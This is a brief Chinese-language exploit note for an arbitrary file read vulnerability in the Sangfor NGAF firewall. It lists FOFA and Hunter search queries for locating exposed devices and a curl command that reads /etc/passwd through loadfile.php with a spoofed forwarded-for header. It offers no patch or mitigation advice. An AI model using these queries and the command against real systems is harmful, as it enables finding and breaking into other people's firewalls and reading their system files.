## 深信服下一代防火墙NGAF任意文件读取漏洞

## fofa:

"Redirect.php?url=/LogInOut.php" && port="85"

## hunter:
web.body="LogInOut.php?type=logout"

## 漏洞复现
```
curl --insecure  https://<host>:85/svpn_html/loadfile.php?file=/etc/./passwd -H "y-forwarded-for: 127.0.0.1"

```

![](images/NKIVK640?wx_fmt=png&wxfrom=5&wx_lazy=1&wx_co=1)



